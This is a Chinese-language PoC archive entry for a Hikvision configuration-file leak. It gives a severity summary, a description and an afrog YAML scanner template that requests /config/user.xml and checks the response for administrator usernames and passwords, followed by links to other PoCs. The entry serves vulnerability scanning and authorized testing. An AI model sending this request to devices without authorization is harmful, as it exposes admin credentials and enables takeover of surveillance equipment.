---
title: 'hikvision-info-leak: hikvision 配置文件泄露'
cve: ''
severity: 高危
type: ''
vendor: hikvision
product: hikvision
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/hikvision-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/DDhkQ7PfOSrUJ2W7owsd9Iff1fhPZuV9rbEwTNDPhLTFBBL4CKsAI8nTaSrWsKXzBsk8b4Fp8PCNNRZ9Hbp7nyX-7JQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hikvision-info-leak.yaml
- https://github.com/izj007/wechat/blob/main/articles/%5BAI%E4%B8%8E%E7%BD%91%E5%AE%89%5D-2023-10-21-%E3%80%900day%E3%80%91%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E5%86%85%E7%BD%91%E9%9B%86%E6%9D%83%E8%B4%A6%E6%88%B7%E5%AF%86%E7%A0%81%EF%BC%89%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2759.html
- https://github.com/GhostInShellX404/HikvisionExploitGUI
- https://cve.imfht.com/poc_detail/0c9fa10d4c8b134e72fd4631d2201ab0d984c371
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/hikvision-info-leak.yml
- https://cn-sec.com/archives/1788421.html
- https://buaq.net/go-168501.html
- https://qkl.seebug.org/appdir/Hikvision
---

# hikvision-info-leak: hikvision 配置文件泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DDhkQ7PfOSrUJ2W7owsd9Iff1fhPZuV9rbEwTNDPhLTFBBL4CKsAI8nTaSrWsKXzBsk8b4Fp8PCNNRZ9Hbp7nyX-7JQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hikvision
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

hikvision 存在目录浏览漏洞，攻击者可以通过访问/config/user.xml来获取hikvision设备的管理员账号密码等信息。

## PoC

```yaml
id: hikvision-info-leak

info:
  name: hikvision 配置文件泄露
  author: tangshoupu
  severity: high
  verified: false
  description: |-
    hikvision 存在目录浏览漏洞，攻击者可以通过访问/config/user.xml来获取hikvision设备的管理员账号密码等信息。
  reference:
    - https://www.seebug.org/vuldb/ssvid-91762
  tags: hikvision,disclosure
  created: 2023/10/29

rules:
  r0:
    request:
      method: GET
      path: /config/user.xml
    expression: response.status == 200 && response.body.bcontains(b'<user name=') && response.body.bcontains(b'password="')
expression: r0()
```

独立文件：[`pocs/2025/2025_hikvision-info-leak-hikvision-配置文件泄露.yaml`](../../pocs/2025/2025_hikvision-info-leak-hikvision-配置文件泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/hikvision-info-leak.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/hikvision-info-leak.yaml
- https://github.com/izj007/wechat/blob/main/articles/%5BAI%E4%B8%8E%E7%BD%91%E5%AE%89%5D-2023-10-21-%E3%80%900day%E3%80%91%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%EF%BC%88%E5%86%85%E7%BD%91%E9%9B%86%E6%9D%83%E8%B4%A6%E6%88%B7%E5%AF%86%E7%A0%81%EF%BC%89%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2759.html
- https://github.com/GhostInShellX404/HikvisionExploitGUI
- https://cve.imfht.com/poc_detail/0c9fa10d4c8b134e72fd4631d2201ab0d984c371
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/hikvision-info-leak.yml
- https://cn-sec.com/archives/1788421.html
- https://buaq.net/go-168501.html
- https://qkl.seebug.org/appdir/Hikvision
